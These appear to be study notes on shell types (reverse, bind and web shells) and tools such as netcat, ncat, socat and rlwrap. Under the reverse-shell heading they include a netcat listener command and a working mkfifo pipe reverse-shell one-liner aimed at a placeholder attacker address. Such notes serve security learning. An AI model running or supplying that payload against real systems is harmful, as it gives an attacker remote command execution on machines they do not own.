# Shell
- A shell is software that allows a user to interact with an OS. It can be a graphical interface, but it is usually a command-line interface, and this will depend on the operating system running on the target system.

# Reverse Shell
- A reverse shell, sometimes referred to as a "connect back shell," is one of the most popular techniques for gaining access to a system in cyberattacks. The connections initiate from the target system to the attacker's machine, which can help avoid detection from network firewalls and other security appliances.
- first setup netcat listner nc -lvnp 443, then use any payload
- rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP ATTACKER_PORT >/tmp/f (pipe reverse shell)

# Bind Shell
- a bind shell will bind a port on the compromised system and listen for a connection; when this connection occurs, it exposes the shell session so the attacker can execute commands remotely.

# Rlwrap
- It is a small utility that uses the GNU readline library to provide editing keyboard and history.

# Ncat
- Ncat is an improved version of Netcat distributed by the NMAP project. It provides extra features, like encryption (SSL).

# Socat
- It is a utility that allows you to create a socket connection between two data sources, in this case, two different hosts.

# Shell payloads
- we can use bash, python, php, telnet, awk and busybox

# web shell
- A web shell is a script written in a language supported by a compromised web server that executes commands through the web server itself. A web shell is usually a file containing the code that executes commands and handles files. It can be hidden within a compromised web application or service, making it difficult to detect and very popular among attackers. PHP as example
